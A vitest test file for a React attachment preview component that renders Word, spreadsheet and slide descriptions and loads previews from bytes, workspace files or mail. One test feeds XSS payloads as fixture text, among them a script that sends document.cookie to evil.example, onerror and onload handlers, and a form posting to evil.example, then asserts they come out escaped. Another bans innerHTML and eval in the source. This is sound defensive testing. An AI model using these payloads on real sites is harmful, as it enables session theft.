import { readFileSync } from 'node:fs';
import { join } from 'node:path';
import { createElement } from 'react';
import { renderToStaticMarkup } from 'react-dom/server';
import { describe, expect, it } from 'vitest';
import { ATTACH_COPY } from '../../../src/renderer/src/features/attachments/copy';
import { loadPreview, pictureSrc, PreviewDocView, PreviewFrame, sourceName } from '../../../src/renderer/src/features/attachments/previewDoc';
import type { PreviewApi, PreviewSource } from '../../../src/renderer/src/features/attachments/previewDoc';
import type { PreviewBlock, PreviewDoc, PreviewResult } from '../../../src/shared/attachments';

const PIXEL = 'iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mNkYPhfDwAChwGA60e6kgAAAABJRU5ErkJggg==';

const doc = (blocks: PreviewBlock[], notes: string[] = [], format: PreviewDoc['format'] = 'docx'): PreviewDoc => ({ title: 'file', format, blocks, notes });
const html = (d: PreviewDoc): string => renderToStaticMarkup(createElement(PreviewDocView, { doc: d }));

const WORD = doc([
  { kind: 'heading', level: 1, text: 'Offer 2026' },
  { kind: 'paragraph', text: 'Dear Ms Li,\nplease find our offer below.' },
  { kind: 'heading', level: 9, text: 'Deep' },
  { kind: 'table', rows: [['Item', 'Price'], ['Mug', '4.50']], moreRows: 0, moreCols: 0 },
  { kind: 'image', mediaType: 'image/png', dataBase64: PIXEL },
]);

const SHEET = doc(
  [{ kind: 'table', name: 'Orders', rows: [['Id', 'Total'], ['1', '10'], ['2', '12']], moreRows: 1500, moreCols: 3 }],
  ['Only the first 500 rows of each sheet are shown.'],
  'xlsx',
);

const SLIDES = doc(
  [
    { kind: 'slide', n: 1, title: 'Plan', lines: ['Open in May', 'Hire two'], notes: 'Mention the lease' },
    { kind: 'slide', n: 2, lines: [] },
    { kind: 'note', text: '98 more slides are not shown.' },
  ],
  [],
  'pptx',
);

describe('PreviewDocView (P-306): a document drawn from its description', () => {
  it('draws headings, paragraphs, a table and a picture', () => {
    const out = html(WORD);
    expect(out).toContain('<h2 class="preview-heading">Offer 2026</h2>');
    // Levels stay within h2..h6 whatever the file claims.
    expect(out).toContain('<h6 class="preview-heading">Deep</h6>');
    expect(out).toContain('<p class="preview-paragraph">Dear Ms Li,\nplease find our offer below.</p>');
    expect(out).toContain('data-testid="preview-table"');
    expect(out).toContain('<tr><td>Item</td><td>Price</td></tr><tr><td>Mug</td><td>4.50</td></tr>');
    expect(out).toContain(`<img class="preview-image" src="data:image/png;base64,${PIXEL}" alt="${ATTACH_COPY.pictureAlt}"/>`);
    expect(out).not.toContain('more row');
  });

  it('says how many rows and columns were left out', () => {
    const out = html(SHEET);
    expect(out).toContain('<caption>Orders</caption>');
    expect(out).toContain('1,500 more rows not shown');
    expect(out).toContain('3 more columns not shown');
    expect(out).toContain('data-testid="preview-note">Only the first 500 rows of each sheet are shown.</p>');
    expect(ATTACH_COPY.moreRows(1)).toBe('1 more row not shown');
  });

  it('draws slides with their number, title, lines and notes', () => {
    const out = html(SLIDES);
    expect(out).toContain('data-testid="preview-slide-1"');
    expect(out).toContain('data-testid="preview-slide-2"');
    expect(out).toContain('<h3 class="preview-slide-title">Plan</h3>');
    expect(out).toContain('<li>Open in May</li><li>Hire two</li>');
    expect(out).toContain('Mention the lease');
    expect(out).toContain('data-testid="preview-note">98 more slides are not shown.</p>');
  });

  it('shows everything from the file as text: markup in it does nothing', () => {
    const hostile = doc([
      { kind: 'heading', level: 1, text: '<img src=x onerror=alert(1)>' },
      { kind: 'paragraph', text: '<script>fetch("https://evil.example/"+document.cookie)</script>' },
      { kind: 'table', name: '<b>x</b>', rows: [['<iframe src="https://evil.example"></iframe>', '"><svg onload=alert(1)>']], moreRows: 0, moreCols: 0 },
      { kind: 'slide', n: 1, title: '<a href="javascript:alert(1)">x</a>', lines: ['<style>*{display:none}</style>'], notes: '<object data=x>' },
      { kind: 'note', text: '<form action="https://evil.example"><input name=p></form>' },
    ]);
    const out = html(hostile);
    for (const tag of ['<script', '<iframe', '<svg', '<a ', '<style', '<object', '<form', '<input', '<b>', 'onerror=alert(1)>']) {
      expect(out.includes(tag) && !out.includes(tag.replace('<', '&lt;')), tag).toBe(false);
    }
    expect(out).toContain('&lt;script&gt;');
    expect(out).toContain('&lt;iframe src=');
    // The only tags on the page are the ones this component writes.
    const tags = new Set([...out.matchAll(/<([a-z0-9]+)[\s>]/g)].map((m) => m[1]));
    expect([...tags].sort()).toEqual(['caption', 'div', 'h2', 'h3', 'li', 'p', 'section', 'span', 'table', 'tbody', 'td', 'tr', 'ul']);
  });

  it('shows only real pictures of the four types', () => {
    expect(pictureSrc('image/png', PIXEL)).toBe(`data:image/png;base64,${PIXEL}`);
    expect(pictureSrc('image/gif', 'R0lGODlh')).toBe('data:image/gif;base64,R0lGODlh');
    // An SVG is a document that can carry scripts; a data address of another kind is not a picture.
    expect(pictureSrc('image/svg+xml', 'PHN2Zz4=')).toBeNull();
    expect(pictureSrc('text/html', 'PGI+')).toBeNull();
    expect(pictureSrc('image/png', '')).toBeNull();
    expect(pictureSrc('image/png', 'AAAA" onerror="alert(1)')).toBeNull();
    expect(pictureSrc('image/png', 'AAAA,<script>')).toBeNull();
    const out = html(doc([{ kind: 'image', mediaType: 'image/svg+xml' as 'image/png', dataBase64: 'PHN2Zz4=' }]));
    expect(out).not.toContain('<img');
    expect(out).toContain(ATTACH_COPY.pictureUnshown);
  });

  it('leaves out a block kind it does not know, and says so when a file has nothing to show', () => {
    expect(html(doc([{ kind: 'html', html: '<b>x</b>' } as unknown as PreviewBlock]))).toBe('<div class="preview-doc"></div>');
    expect(html(doc([]))).toContain(ATTACH_COPY.empty);
  });

  it('is built without any way to put markup on the page', () => {
    const dir = join(__dirname, '../../../src/renderer/src/features/attachments');
    const source = readFileSync(join(dir, 'PreviewPane.tsx'), 'utf8') + readFileSync(join(dir, 'previewDoc.ts'), 'utf8');
    const code = source.replace(/\/\*[\s\S]*?\*\//g, '').replace(/\/\/.*$/gm, '');
    for (const banned of ['dangerouslySetInnerHTML', 'innerHTML', 'iframe', 'webview', "'object'", "'embed'", 'srcDoc', 'document.write', 'eval(']) {
      expect(code, banned).not.toContain(banned);
    }
  });
});

describe('the pane and its three sources', () => {
  const frame = (state: Parameters<typeof PreviewFrame>[0]['state']): string => renderToStaticMarkup(createElement(PreviewFrame, { name: 'offer.docx', state, onClose: () => undefined }));

  it('has a title, a close button and the document', () => {
    const out = frame({ phase: 'done', result: { ok: true, doc: WORD } });
    expect(out).toContain('data-testid="preview-pane"');
    expect(out).toContain('data-testid="preview-close"');
    expect(out).toContain('<h2 class="preview-title">offer.docx</h2>');
    expect(out).toContain('Offer 2026');
    expect(out).toContain(ATTACH_COPY.previewIntro);
  });

  it('shows one plain sentence while loading and when the file cannot be shown', () => {
    expect(frame({ phase: 'loading' })).toContain(ATTACH_COPY.previewLoading);
    const failed = frame({ phase: 'done', result: { ok: false, reason: 'macro', message: 'This file contains macros, so it was not opened.' } });
    expect(failed).toContain('data-testid="preview-error"');
    expect(failed).toContain('This file contains macros, so it was not opened.');
    expect(failed).toContain('data-testid="preview-close"');
    expect(frame({ phase: 'done', result: { ok: false, reason: 'crash', message: '' } })).toContain(ATTACH_COPY.previewFailed);
  });

  it('asks the right place for each kind of source', async () => {
    const asked: string[] = [];
    const ok: PreviewResult = { ok: true, doc: WORD };
    const api: PreviewApi = {
      attachments: {
        preview: (name, bytes) => (asked.push(`preview:${name}:${String(bytes.byteLength)}`), Promise.resolve(ok)),
        previewWorkspaceFile: (botId, path) => (asked.push(`workspace:${botId}:${path}`), Promise.resolve(ok)),
      },
      mail: { previewAttachment: (mailboxId, messageId, attachmentId) => (asked.push(`mail:${mailboxId}:${messageId}:${attachmentId}`), Promise.resolve(ok)) },
    };
    const sources: PreviewSource[] = [
      { kind: 'bytes', name: 'offer.docx', bytes: new Uint8Array(3) },
      { kind: 'workspace', botId: 'assistant', path: 'reports/q1.xlsx' },
      { kind: 'mail', mailboxId: 'm1', messageId: 'msg', attachmentId: 'att', name: 'invoice.pdf' },
    ];
    for (const source of sources) expect(await loadPreview(source, api)).toBe(ok);
    expect(asked).toEqual(['preview:offer.docx:3', 'workspace:assistant:reports/q1.xlsx', 'mail:m1:msg:att']);
    expect(sources.map(sourceName)).toEqual(['offer.docx', 'q1.xlsx', 'invoice.pdf']);
    expect(sourceName({ kind: 'workspace', botId: 'b', path: 'C:\\work\\a.docx' })).toBe('a.docx');
  });

  it('turns a failed call into a plain refusal, never an exception', async () => {
    const api: PreviewApi = {
      attachments: { preview: () => Promise.reject(new Error('bridge gone')), previewWorkspaceFile: () => Promise.reject(new Error('x')) },
      mail: { previewAttachment: () => Promise.reject(new Error('x')) },
    };
    expect(await loadPreview({ kind: 'bytes', name: 'a.pdf', bytes: new Uint8Array(1) }, api)).toEqual({ ok: false, reason: 'unavailable', message: ATTACH_COPY.previewFailed });
  });
});

describe('the composer chips', () => {
  it('carries the test ids the end-to-end suite uses', () => {
    const composer = readFileSync(join(__dirname, '../../../src/renderer/src/features/chat/Composer.tsx'), 'utf8');
    for (const id of ['data-testid="attach-input"', 'data-testid={`attach-chip-${', 'data-testid="attach-chip-preview"', 'data-testid="attach-refusal"', 'data-testid="attachment-chip"', 'data-testid="picture-input"', 'data-testid="attachment-note"']) {
      expect(composer, id).toContain(id);
    }
  });
});
